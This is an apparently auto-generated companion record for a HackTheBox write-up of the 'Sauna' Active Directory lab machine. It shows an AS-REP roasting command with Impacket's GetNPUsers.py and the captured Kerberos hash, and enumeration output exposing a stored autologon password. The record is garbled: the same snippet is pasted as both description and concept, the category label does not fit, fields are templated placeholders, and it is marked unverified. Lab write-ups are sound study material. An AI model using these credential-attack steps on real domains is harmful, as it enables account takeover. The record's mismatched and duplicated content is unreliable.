# Sauna - {target_ip}

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CFC954A97C9F5AEF`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Sauna/DaWoschbar-Sauna.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Sauna/DaWoschbar-Sauna.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

PS C:\Users\FSmith\Documents> ./WindowsEnum.ps1 [...] ------------------------------------------ User Autologon Registry Items ------------------------------------------ DefaultDomainName DefaultUserName DefaultPassword ----------------- --------------- --------------- EGOTISTICALBANK EGOTISTICALBANK\svc_loanmanager Moneymakestheworldgoround! [...]

## Concept

PS C:\Users\FSmith\Documents> ./WindowsEnum.ps1 [...] ------------------------------------------ User Autologon Registry Items ------------------------------------------ DefaultDomainName DefaultUserName DefaultPassword ----------------- --------------- --------------- EGOTISTICALBANK EGOTISTICALBANK\svc_loanmanager Moneymakestheworldgoround! [...]

## Objective

Reproduce the documented solution for Sauna - {target_ip} and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Recon
- user might be vulnerable to a kerberoast attack, this can be done using the GetNPUsers.py:

## Tools

nmap, gobuster, python, strings, file, john, impacket, bloodhound, evil-winrm

## Phases

### recon: Recon

Exported from www.nuclino.com 1/9 Nmap scan report for {target_ip} Host is up (0.072s latency). Not shown: 989 filtered ports

### exploitation: user might be vulnerable to a kerberoast attack, this can be done using the GetNPUsers.py:

GetNPUsers.py -k -no-pass -dc-ip {target_ip} egotistical-bank.local/fsmith Impacket v0.9.21 - Copyright 2020 SecureAuth Corporation [*] Getting TGT for fsmith $krb5asrep$23$fsmith@EGOTISTICAL- BANK.LOCAL:9309145f3023355b1c2997d0ac1027b2$11f0a3b37cf939926a3e99ae2a64939bfe490d191bd 0b2dd7c2d868a5db53dc89ccf484c85221e6f70724df9bc0df535a4916b36b1a4e66cde4f3a8c64cb663c8ca4 2bd3dde7169dd1eab2623afe4d7f454e3f0bf43c59682b20905b62ad650331c1bd6300641680abea55f5c89b 8cec6a50e6770ce0669cbbce4c358f8a9801092

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Sauna/DaWoschbar-Sauna.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Sauna/DaWoschbar-Sauna.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
